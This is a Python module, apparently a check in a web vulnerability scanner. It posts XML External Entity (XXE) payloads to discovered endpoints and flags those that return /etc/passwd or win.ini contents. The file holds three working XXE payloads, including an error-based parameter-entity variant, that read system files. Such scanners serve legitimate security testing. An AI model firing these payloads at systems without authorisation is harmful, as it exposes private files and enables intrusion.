import re
from concurrent.futures import ThreadPoolExecutor, as_completed

from webbuddy.sdk import Finding, Module, Option, http

MAX_URLS = 25

PASSWD_SIGNATURE = re.compile(r"root:.*?:0:0:")
WININI_SIGNATURE = re.compile(r"\[fonts\]|\[extensions\]|for 16-bit app support", re.I)

PAYLOADS = [
    ('<?xml version="1.0" encoding="ISO-8859-1"?>'
     '<!DOCTYPE foo [<!ELEMENT foo ANY><!ENTITY xxe SYSTEM "file:///etc/passwd">]>'
     '<foo>&xxe;</foo>', PASSWD_SIGNATURE, "Linux /etc/passwd via SYSTEM entity"),
    ('<?xml version="1.0" encoding="ISO-8859-1"?>'
     '<!DOCTYPE foo [<!ELEMENT foo ANY><!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">]>'
     '<foo>&xxe;</foo>', WININI_SIGNATURE, "Windows win.ini via SYSTEM entity"),
    ('<?xml version="1.0" encoding="ISO-8859-1"?>'
     '<!DOCTYPE foo [<!ELEMENT foo ANY><!ENTITY % xxe SYSTEM "file:///etc/passwd">'
     '<!ENTITY % eval "<!ENTITY &#x25; error SYSTEM \'file:///nonexistent/%xxe;\'>">'
     '%eval; %error;]><foo/>', PASSWD_SIGNATURE, "Linux /etc/passwd via parameter-entity"),
]

HEADERS = {"Content-Type": "application/xml"}


@Module(dependencies=["passive-url-extract", "web-spider"],
        description="Sends XXE payloads as XML POST bodies and confirms via file-content signatures",
        options=[Option("target", "Test only this URL, bypassing discovered endpoints"),
                Option("file", "File of URLs to test, one per line")])
def XxeCheck(target, context):
    Urls = TargetUrls(context, target)[:MAX_URLS]
    if not Urls:
        return []

    Findings, Seen = [], set()
    with ThreadPoolExecutor(max_workers=min(context.concurrency, 20)) as Pool:
        Futures = {}
        for Url in Urls:
            for Payload, Signature, Label in PAYLOADS:
                Futures[Pool.submit(http.Post, Url, Payload, None, HEADERS, 10, context.rate)] = (Url, Signature, Label)
        for Future in as_completed(Futures):
            Url, Signature, Label = Futures[Future]
            Key = Url.split("?")[0]
            if Key in Seen:
                continue
            try:
                Response = Future.result()
            except Exception:
                continue
            if Response.status and Signature.search(Response.text):
                Seen.add(Key)
                Findings.append(Finding("XML External Entity (XXE) Injection", Url, severity="critical",
                                        module="xxe-check", evidence=Label))
    return Findings


def TargetUrls(context, host):
    Candidates = [host] + context.Assets(kind="url", source=host) + context.Assets(kind="api_endpoint", source=host)
    if getattr(context, "request", None):
        Candidates.insert(0, context.request.url)
    Seen, Out = set(), []
    for Link in Candidates:
        Base = Link.split("?")[0]
        if Base not in Seen:
            Seen.add(Base)
            Out.append(Base)
    return Out
